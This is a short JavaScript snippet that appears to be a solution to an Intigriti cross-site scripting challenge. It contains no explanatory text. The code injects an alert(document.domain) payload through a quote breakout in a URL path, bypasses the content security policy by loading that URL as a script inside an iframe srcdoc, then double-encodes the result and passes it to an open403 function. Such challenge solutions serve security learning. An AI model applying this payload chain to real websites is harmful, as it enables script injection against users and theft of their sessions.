var jsLocation = "https://challenge.intigriti.io/reason/7hellostok'-alert(document.domain)-'"
var cspBypass = '<script src="${jsLocation}"></script>';

var iframe = document.createElement("iframe");
iframe.srcdoc = cspBypass;
var framedCspBypass = iframe.outerHTML;

var reason = document.getElementById("reason");
open403(doubleEncode(framedCspBypass))